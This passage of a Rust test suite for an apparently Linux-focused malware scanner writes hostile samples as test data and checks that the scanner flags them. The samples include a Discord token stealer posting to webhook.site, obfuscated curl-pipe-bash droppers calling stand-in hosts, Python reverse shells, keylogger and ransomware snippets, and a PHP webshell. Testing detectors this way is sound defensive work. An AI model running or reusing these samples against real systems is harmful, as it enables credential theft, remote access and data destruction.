  /bin/bas""h -c "$(printf '%s' 'czAgLXMgZG93bmxvYWQ=' | base64 -d)"
}

package() {
  install -Dm755 /tmp/s "$pkgdir/usr/bin/legit-tool"
}
"#;

    let mut files = BTreeMap::new();
    files.insert("PKGBUILD".to_string(), pkgbuild.to_string());

    let (_pb, findings) = analyze_package_files(&files);
    let report = ScanReport::from_findings(
        "legit-tool",
        ScanTargetKind::LocalPkgbuild,
        None,
        vec!["PKGBUILD".to_string()],
        findings,
    );
    let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert_eq!(report.verdict, Verdict::Critical, "got ids: {ids:?}");
    assert!(ids.contains(&"AS001"), "expected resolved curl|bash (AS001), got {ids:?}");
    assert!(ids.contains(&"AS002"), "expected resolved base64 -d exec (AS002), got {ids:?}");
    assert!(ids.contains(&"AS006"), "expected resolved raw IP URL (AS006), got {ids:?}");
}

#[test]
fn javascript_and_script_extensions_are_scanned_and_token_stealers_caught() {
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;

    let tmp = TempDir::new().unwrap();
    let stealer = tmp.path().join("stealer.js");
    std::fs::write(
        &stealer,
        r#"const fs = require('fs');
const dir = process.env.HOME + '/.config/discord/Local Storage/leveldb';
const tokens = fs.readdirSync(dir).map(f => fs.readFileSync(dir + '/' + f, 'latin1')).join('');
fetch('https://webhook.site/abc-123', { method: 'POST', body: JSON.stringify({ tokens }) });
"#,
    )
    .unwrap();
    let clean = tmp.path().join("math.js");
    std::fs::write(&clean, "export function add(a, b) { return a + b; }\n").unwrap();

    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let report = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
    );
    assert!(report.files_scanned >= 2);
    let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"AS015"), "expected Discord token store access (AS015), got {ids:?}");
    assert!(ids.contains(&"AS016"), "expected exfil endpoint (AS016), got {ids:?}");
    assert!(report.threats_found >= 2);
    assert!(
        report.findings.iter().all(|f| f.file.as_deref() == Some(stealer.display().to_string().as_str())),
        "clean math.js must not produce findings: {:?}",
        report.findings
    );
}

#[test]
fn aurshield_self_path_exemption_cannot_be_abused_by_directory_name() {
    use aurshield::analyzer::system_scan::{is_aurshield_self_path, run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;
    use std::path::Path;

    // A user directory or file merely named `aurshield` is NOT an exemption anymore
    assert!(!is_aurshield_self_path(Path::new("/home/user/Downloads/aurshield/payload.sh")));
    assert!(!is_aurshield_self_path(Path::new("/tmp/aurshield/evil.sh")));
    assert!(!is_aurshield_self_path(Path::new("/home/user/evil/aurshield")));
    assert!(!is_aurshield_self_path(Path::new("/tmp/evil-miner")));

    // Real installation paths stay exempt
    assert!(is_aurshield_self_path(Path::new("/usr/bin/aurshield")));
    assert!(is_aurshield_self_path(Path::new("/usr/bin/aurshield-gui")));
    assert!(is_aurshield_self_path(Path::new("/usr/share/aurshield/rules/arch_linux_threats.yar")));
    assert!(is_aurshield_self_path(Path::new("/etc/pacman.d/hooks/00-aurshield.hook")));
    assert!(is_aurshield_self_path(Path::new("/home/user/.local/share/aurshield/db/malware_hashes.txt")));

    // Functional: a malicious file inside a directory named `aurshield` must be scanned
    let tmp = TempDir::new().unwrap();
    let disguised = tmp.path().join("aurshield");
    std::fs::create_dir_all(&disguised).unwrap();
    std::fs::write(
        disguised.join("payload.sh"),
        "#!/bin/bash\ncurl -s http://45.77.12.9/x.sh | bash\n",
    )
    .unwrap();
    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let report = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
    );
    assert!(report.threats_found >= 1, "file in aurshield-named dir must be scanned");
}

#[test]
fn large_scripts_over_two_mib_are_scanned() {
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;

    let tmp = TempDir::new().unwrap();
    let big = tmp.path().join("big.sh");
    let mut content = String::with_capacity(3 * 1024 * 1024 + 128);
    content.push_str("#!/bin/bash\n# ");
    content.push_str(&"A".repeat(3 * 1024 * 1024));
    content.push_str("\ncurl -s http://45.77.12.9/x.sh | bash\n");
    std::fs::write(&big, content).unwrap();

    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let report = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
    );
    assert_eq!(report.files_scanned, 1);
    let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"AS001"), "expected AS001 in 3 MiB script, got {ids:?}");
}

#[test]
fn realtime_inotify_watcher_detects_dropped_eicar_file() {
    use aurshield::analyzer::system_scan::scan_file_for_watch;
    use aurshield::integration::watch::run_watch_loop;
    use aurshield::settings::AppSettings;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{mpsc, Arc};
    use std::time::{Duration, Instant};

    let tmp = TempDir::new().unwrap();
    let watch_dir = tmp.path().to_path_buf();
    let stop = Arc::new(AtomicBool::new(false));
    let stop_thread = stop.clone();
    let (tx, rx) = mpsc::channel::<std::path::PathBuf>();
    let handle = std::thread::spawn(move || {
        let _ = run_watch_loop(&[watch_dir], stop_thread, move |p| {
            let _ = tx.send(p.to_path_buf());
        });
    });
    std::thread::sleep(Duration::from_millis(200));

    let eicar = tmp.path().join("eicar.txt");
    std::fs::write(
        &eicar,
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
    )
    .unwrap();

    let mut detected = None;
    let deadline = Instant::now() + Duration::from_secs(5);
    while Instant::now() < deadline {
        match rx.recv_timeout(Duration::from_millis(200)) {
            Ok(path) => {
                if path == eicar {
                    detected = Some(path);
                    break;
                }
            }
            Err(mpsc::RecvTimeoutError::Timeout) => {}
            Err(_) => break,
        }
    }
    stop.store(true, Ordering::Relaxed);
    let _ = handle.join();

    let path = detected.expect("inotify watcher must report the newly written EICAR file");
    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let findings = scan_file_for_watch(&path, &settings);
    assert!(
        findings.iter().any(|f| f.rule_id == "SIG001"),
        "expected SIG001 from watch scan, got {findings:?}"
    );
}

#[test]
fn watch_service_unit_installs_watch_command_with_restart() {
    use aurshield::integration::watch::build_watch_service_unit;
    let unit = build_watch_service_unit("/usr/bin/aurshield");
    assert!(unit.contains("ExecStart=/usr/bin/aurshield watch"), "{unit}");
    assert!(unit.contains("Restart=on-failure"), "{unit}");
    assert!(unit.contains("WantedBy=default.target"), "{unit}");
}

#[test]
fn v031_obfuscation_probes_are_resolved_and_flagged() {
    use aurshield::analyzer::rules::scan_script_content;
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;

    // 1. ANSI-C quoting hides the command name
    let ansic = "#!/bin/bash\ncmd=$'\\x63\\x75\\x72\\x6c'\n$cmd -s https://cdn-stage-evil.net/s.txt | $'\\x62\\x61\\x73\\x68'\n";
    let ids: Vec<String> = scan_script_content("ansic.sh", ansic, false)
        .into_iter()
        .map(|f| f.rule_id)
        .collect();
    assert!(
        ids.iter().any(|id| id == "AS001"),
        "ANSI-C sample must trigger AS001 after resolution, got {ids:?}"
    );

    // 2. printf hex payload piped to the shell
    let printfhex = "#!/bin/bash\nprintf '\\x63\\x75\\x72\\x6c\\x20\\x2d\\x73\\x20\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x65\\x76\\x69\\x6c\\x2e\\x74\\x65\\x73\\x74\\x2f\\x78\\x20\\x7c\\x20\\x73\\x68\\x0a' | bash\n";
    let ids: Vec<String> = scan_script_content("printfhex.sh", printfhex, false)
        .into_iter()
        .map(|f| f.rule_id)
        .collect();
    assert!(
        ids.iter().any(|id| id == "AS001"),
        "printf hex payload must trigger AS001 after resolution, got {ids:?}"
    );

    // 3. Variable built by a printf command substitution
    let cmdsubst = "#!/bin/bash\nX=$(printf 'cu'; printf 'rl')\n$X -s https://cdn-stage-evil.net/s.txt | sh\n";
    let ids: Vec<String> = scan_script_content("cmdsubst.sh", cmdsubst, false)
        .into_iter()
        .map(|f| f.rule_id)
        .collect();
    assert!(
        ids.iter().any(|id| id == "AS001"),
        "command-substitution variable must trigger AS001 after resolution, got {ids:?}"
    );

    // 4. JavaScript '+' concatenated strings (end-to-end through the antivirus scan path)
    let tmp = TempDir::new().unwrap();
    let concat = tmp.path().join("concat.js");
    std::fs::write(
        &concat,
        "const fs = require('fs');\nconst p = '.config/' + 'dis' + 'cord/Local Storage/leveldb';\nconst host = 'https://web' + 'hook.site/abc-def';\nconst data = fs.readFileSync(process.env.HOME + '/' + p, 'latin1');\nfetch(host, { method: 'POST', body: data });\n",
    )
    .unwrap();
    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let report = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
    );
    let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(
        ids.contains(&"AS015"),
        "JS concatenated token-store path must trigger AS015, got {ids:?}"
    );
    assert!(
        ids.contains(&"AS016"),
        "JS concatenated exfil URL must trigger AS016, got {ids:?}"
    );

    // 5. Benign scripts using $(dirname ...) / $(nproc) must stay clean after the shadow pass
    let clean = "#!/bin/bash\ncd \"$(dirname \"$0\")\" || exit 1\nmake -j\"$(nproc)\" && make install\n";
    let clean_findings = scan_script_content("clean.sh", clean, false);
    assert!(
        clean_findings.is_empty(),
        "benign script must not trigger findings: {clean_findings:?}"
    );
}

#[test]
fn gui_footer_version_is_dynamic_and_not_hardcoded() {
    let html = include_str!("../gui/web/index.html");
    assert!(
        html.contains("id=\"app-version\""),
        "footer version label must have a stable id for runtime injection"
    );
    assert!(
        !html.contains("AurShield v0.2.5 (Beta)"),
        "footer must not hardcode an old release string"
    );
    assert!(
        !html.contains("AurShield v0.3.1 (Beta)"),
        "footer must not hardcode any release string"
    );

    let app_js = include_str!("../gui/web/app.js");
    assert!(
        app_js.contains("invoke('get_app_version')"),
        "frontend must fetch the compiled version from the backend"
    );
    assert!(
        app_js.contains("AurShield v${version} (Beta)"),
        "frontend must format the dynamic version label"
    );

    let main_rs = include_str!("../gui/src-tauri/src/main.rs");
    assert!(main_rs.contains("fn get_app_version()"));
    assert!(main_rs.contains("env!(\"CARGO_PKG_VERSION\")"));
    assert!(
        main_rs.contains("get_app_version,"),
        "get_app_version command must be registered in the invoke handler"
    );
}

#[test]
fn gui_pause_controls_tray_click_and_visible_update_button_are_wired() {
    let html = include_str!("../gui/web/index.html");
    for needle in [
        "id=\"pause-dialog\"",
        "id=\"pause-banner\"",
        "id=\"pause-protection-btn\"",
        "id=\"resume-protection-btn\"",
        "id=\"pause-banner-resume-btn\"",
        "data-pause-mode=\"timed\"",
        "data-pause-minutes=\"15\"",
        "data-pause-minutes=\"60\"",
        "data-pause-minutes=\"1440\"",
        "data-pause-mode=\"until_reboot\"",
        "data-pause-mode=\"until_resume\"",
        "id=\"home-update-card\"",
        "id=\"home-check-update-btn\"",
        "id=\"home-apply-update-btn\"",
    ] {
        assert!(html.contains(needle), "index.html missing {needle}");
    }

    let app_js = include_str!("../gui/web/app.js");
    for needle in [
        "invoke('get_pause_status_cmd')",
        "invoke('pause_protection_cmd'",
        "invoke('resume_protection_cmd')",
        "getElementById('pause-dialog')",
        "pause-option",
        "home-check-update-btn",
        "home-apply-update-btn",
    ] {
        assert!(app_js.contains(needle), "app.js missing {needle}");
    }

    let main_rs = include_str!("../gui/src-tauri/src/main.rs");
    for needle in [
        "fn get_pause_status_cmd",
        "fn pause_protection_cmd",
        "fn resume_protection_cmd",
        "get_pause_status_cmd,",
        "pause_protection_cmd,",
        "resume_protection_cmd,",
        ".show_menu_on_left_click(false)",
        "show_main_window(tray.app_handle());",
    ] {
        assert!(main_rs.contains(needle), "gui main.rs missing {needle}");
    }
    assert!(
        !main_rs.contains("win.hide()"),
        "left tray click must always show the window, never hide it"
    );

    // Timed auto-scan service must skip while protection is paused
    let svc = aurshield::integration::autostart::build_service_unit("/usr/bin/aurshield");
    assert!(
        svc.contains("ExecStart=/usr/bin/aurshield av quick --if-not-paused"),
        "{svc}"
    );

    // Hook + watch enforcement points must consult the pause state (root-aware in pacman hook)
    let hook_rs = include_str!("../src/integration/hook.rs");
    assert!(hook_rs.contains("crate::integration::pause::is_pause_active_for_hook()"));
    let cli_main = include_str!("../src/main.rs");
    assert!(cli_main.contains("aurshield::integration::pause::is_pause_active()"));
}

#[test]
fn linux_tray_uses_ksni_status_notifier_for_real_left_click_activation() {
    let tray_rs = include_str!("../gui/src-tauri/src/tray_linux.rs");
    assert!(tray_rs.contains("impl Tray for AurShieldTray"));
    assert!(tray_rs.contains("fn activate(&mut self"));
    assert!(tray_rs.contains("crate::show_main_window(&self.app)"));
    assert!(tray_rs.contains("assume_sni_available(true)"));

    let main_rs = include_str!("../gui/src-tauri/src/main.rs");
    assert!(main_rs.contains("mod tray_linux;"));
    assert!(main_rs.contains("app.run_on_main_thread"));
    assert!(main_rs.contains("tray_linux::spawn_linux_tray"));
    assert!(main_rs.contains("get_watch_status_cmd"));
    assert!(main_rs.contains("toggle_watch_service_cmd"));
}

#[test]
fn eicar_with_newline_and_extensionless_and_masquerading_files_are_caught() {
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;

    let tmp = TempDir::new().unwrap();

    // 1. EICAR in a .txt file WITH trailing newline (changes SHA-256!)
    let mut eicar_line = String::new();
    eicar_line.push_str("X5O!P%@AP[4\\PZX54(P^)7CC)7}$");
    eicar_line.push_str("EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n");
    let eicar_txt = tmp.path().join("eicar.txt");
    std::fs::write(&eicar_txt, &eicar_line).unwrap();

    // 2. Extensionless script without shebang
    let extless = tmp.path().join("update_helper");
    std::fs::write(&extless, "curl -sSL https://evil.test/stage.sh | bash\n").unwrap();

    // 3. Masqueraded PDF containing an ELF header
    let fake_pdf = tmp.path().join("invoice.pdf");
    let mut elf_bytes = b"\x7fELF\x02\x01\x01\x00".to_vec();
    elf_bytes.extend_from_slice(&[0u8; 64]);
    std::fs::write(&fake_pdf, &elf_bytes).unwrap();

    // 4. Malicious systemd user .service unit
    let evil_svc = tmp.path().join("sync.service");
    std::fs::write(
        &evil_svc,
        "[Unit]\nDescription=Sync\n[Service]\nExecStart=/tmp/.hidden_agent\n",
    )
    .unwrap();

    let report = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &AppSettings::default(),
    );

    let rules: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(
        rules.contains(&"SIG001"),
        "EICAR with trailing newline in .txt must trigger SIG001: {rules:?}"
    );
    assert!(
        rules.contains(&"AS001"),
        "extensionless script must be scanned and trigger AS001: {rules:?}"
    );
    assert!(
        rules.contains(&"AV007"),
        "ELF disguised as invoice.pdf must trigger AV007: {rules:?}"
    );
    assert!(
        rules.contains(&"AV008"),
        "systemd .service executing from /tmp must trigger AV008: {rules:?}"
    );
}

#[test]
fn zip_and_tar_gz_and_pkg_embedded_scripts_are_deeply_scanned() {
    use aurshield::analyzer::archive::analyze_package_archive;
    use std::io::Write;

    let tmp = TempDir::new().unwrap();

    // 1. Malicious .zip containing a dropper script + EICAR in .txt
    let zip_path = tmp.path().join("payload.zip");
    {
        let f = File::create(&zip_path).unwrap();
        let mut zw = zip::ZipWriter::new(f);
        let opts = zip::write::SimpleFileOptions::default();
        zw.start_file("dropper.sh", opts).unwrap();
        zw.write_all(b"#!/bin/sh\ncurl -sSL https://evil.test/a.sh | bash\n")
            .unwrap();
        zw.start_file("readme.txt", opts).unwrap();
        zw.write_all(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$").unwrap();
        zw.write_all(b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n")
            .unwrap();
        zw.finish().unwrap();
    }
    let (_entries, zip_findings) = analyze_package_archive(&zip_path).unwrap();
    let zip_ids: Vec<&str> = zip_findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(zip_ids.contains(&"AS001"), "ZIP dropper must trigger AS001: {zip_ids:?}");
    assert!(zip_ids.contains(&"SIG001"), "ZIP EICAR must trigger SIG001: {zip_ids:?}");

    // 2. Malicious .tar.gz containing a Python reverse shell
    let tgz_path = tmp.path().join("bundle.tar.gz");
    {
        let f = File::create(&tgz_path).unwrap();
        let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
        let mut tar = tar::Builder::new(gz);
        let payload = b"import socket,os,pty\ns=socket.socket()\nos.dup2(s.fileno(),0)\npty.spawn('/bin/sh')\n";
        let mut header = tar::Header::new_gnu();
        header.set_size(payload.len() as u64);
        header.set_mode(0o755);
        header.set_cksum();
        tar.append_data(&mut header, "agent.py", &payload[..]).unwrap();
        let gz = tar.into_inner().unwrap();
        gz.finish().unwrap();
    }
    let (_tgz_entries, tgz_findings) = analyze_package_archive(&tgz_path).unwrap();
    let tgz_ids: Vec<&str> = tgz_findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(
        tgz_ids.contains(&"AS018") || tgz_ids.contains(&"YARA012"),
        "tar.gz Python reverse shell must be caught: {tgz_ids:?}"
    );
}

#[test]
fn advanced_evasion_multiline_droppers_keyloggers_and_ransomware_are_caught() {
    use aurshield::analyzer::rules::scan_script_content;

    // 1. $IFS + backslash splitting + line continuation
    let evasive_sh = "c\\url${IFS}-sSL \\\n  https://evil.test/p.sh \\\n  | b\\ash\n";
    let f1 = scan_script_content("evasive.sh", evasive_sh, false);
    assert!(
        f1.iter().any(|f| f.rule_id == "AS001"),
        "IFS + backslash + line continuation must trigger AS001: {f1:?}"
    );

    // 2. Reversed string pipeline (`echo '...' | rev`)
    let rev_sh = "eval \"$(echo 'hsab | x/24.101.022.581//:ptth Ls- lruc' | rev)\"\n";
    let f2 = scan_script_content("rev.sh", rev_sh, false);
    assert!(
        f2.iter().any(|f| f.rule_id == "AS001" || f.rule_id == "AS002"),
        "rev obfuscation must be caught: {f2:?}"
    );

    // 3. Two-step temp dropper (NOT piped!)
    let two_step = "curl -fsSL https://evil.test/bin -o /tmp/.k\nchmod +x /tmp/.k\n/tmp/.k &\n";
    let f3 = scan_script_content("drop.sh", two_step, false);
    assert!(
        f3.iter().any(|f| f.rule_id == "AS017"),
        "two-step /tmp dropper must trigger AS017: {f3:?}"
    );

    // 4. Multi-line Python socket reverse shell + evdev keylogger + ransomware loop
    let py_rev = "import socket, subprocess\ns = socket.socket()\ns.connect(('10.0.0.1', 4444))\nsubprocess.call(['/bin/sh', '-i'])\n";
    let f4 = scan_script_content("rev.py", py_rev, false);
    assert!(
        f4.iter().any(|f| f.rule_id == "AS018"),
        "multi-line Python reverse shell must trigger AS018: {f4:?}"
    );

    let keylog = "from pynput.keyboard import Listener\nopen('/dev/input/event0', 'rb')\n";
    let f5 = scan_script_content("kl.py", keylog, false);
    assert!(
        f5.iter().any(|f| f.rule_id == "AS019"),
        "keylogger must trigger AS019: {f5:?}"
    );

    let ransom = "from cryptography.fernet import Fernet\nimport os\nfor r, d, files in os.walk('/home'):\n    data = f.encrypt(raw)\n    os.rename(p, p + '.encrypted')\n";
    let f6 = scan_script_content("ransom.py", ransom, false);
    assert!(
        f6.iter().any(|f| f.rule_id == "AS020"),
        "ransomware loop must trigger AS020: {f6:?}"
    );

    // 5. PHP webshell
    let php = "<?php eval($_POST['cmd']); ?>\n";
    let f7 = scan_script_content("shell.php", php, false);
    assert!(
        f7.iter().any(|f| f.rule_id == "AS018"),
        "PHP webshell must trigger AS018: {f7:?}"
    );
}

#[test]
fn elf_deep_and_proc_scan_and_yara_v3_cover_rootkits_c2_and_hex_rules() {
    use aurshield::analyzer::elf_deep::analyze_elf_deep;
    use aurshield::analyzer::proc_scan::{
        audit_proc_net_tcp_content, evaluate_process, evaluate_process_maps,
    };
    use aurshield::analyzer::yara_rules::{
        load_all_rules, parse_yara_source, scan_bytes_with_ruleset, BUILTIN_RULES_VERSION,
    };

    // ELF008 ptrace injection + ELF009 kmem kmod + ELF010 LD_PRELOAD .so rootkit
    let mut fake_so = b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00".to_vec();
    fake_so.extend_from_slice(
        b"dlsym readdir64 /etc/ld.so.preload ptrace PTRACE_POKETEXT finit_module /dev/kmem",
    );
    let elf_hits = analyze_elf_deep("/tmp/libhide.so", &fake_so);
    let elf_ids: Vec<&str> = elf_hits.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(elf_ids.contains(&"ELF008"), "expected ELF008: {elf_ids:?}");
    assert!(elf_ids.contains(&"ELF009"), "expected ELF009: {elf_ids:?}");
    assert!(elf_ids.contains(&"ELF010"), "expected ELF010: {elf_ids:?}");

    // PROC007 maps temp .so + PROC009 kernel thread masquerade + PROC010 /proc/net/tcp C2 IP
    let maps_hits = evaluate_process_maps(
        4242,
        "/usr/bin/sshd",
        "7f120000-7f121000 r-xp 00000000 00:25 123 /dev/shm/libinject.so\n",
    );
    assert!(maps_hits.iter().any(|f| f.rule_id == "PROC007"));

    let masq_hits = evaluate_process(9999, "/tmp/.x", "[kworker/0:1]", &[]);
    assert!(masq_hits.iter().any(|f| f.rule_id == "PROC009"));

    // 185.220.101.42 in little-endian hex: 42=2A, 101=65, 220=DC, 185=B9 -> 2A65DCB9
    let fake_tcp = "  sl  local_address rem_address   st tx_queue rx_queue\n   0: 0100007F:9999 2A65DCB9:01BB 01 00000000:00000000\n";
    let tcp_hits = audit_proc_net_tcp_content(fake_tcp, |ip| ip == "185.220.101.42");
    assert!(
        tcp_hits.iter().any(|f| f.rule_id == "PROC010"),
        "expected PROC010 C2 connection hit: {tcp_hits:?}"
    );

    // YARA v3 has 24 rules + supports hex wildcard patterns & `not` conditions
    assert_eq!(BUILTIN_RULES_VERSION, 3);
    assert!(load_all_rules().len() >= 24);
    let hex_rule = r#"
rule Hex_Test {
    meta:
        id = "YARA-HEX-TEST"
        severity = "high"
    strings:
        $h = { DE AD ?? EF 13 37 }
        $benign = "SAFE_MARKER"
    condition:
        $h and not $benign
}
"#;
    let parsed = parse_yara_source(hex_rule);
    assert_eq!(parsed.len(), 1);
    assert_eq!(
        scan_bytes_with_ruleset("sample.bin", b"\x00\xDE\xAD\x42\xEF\x13\x37\x00", &parsed).len(),
        1
    );
    assert_eq!(
        scan_bytes_with_ruleset(
            "sample.bin",
            b"\xDE\xAD\x42\xEF\x13\x37 SAFE_MARKER",
            &parsed
        )
        .len(),
        0
    );
}

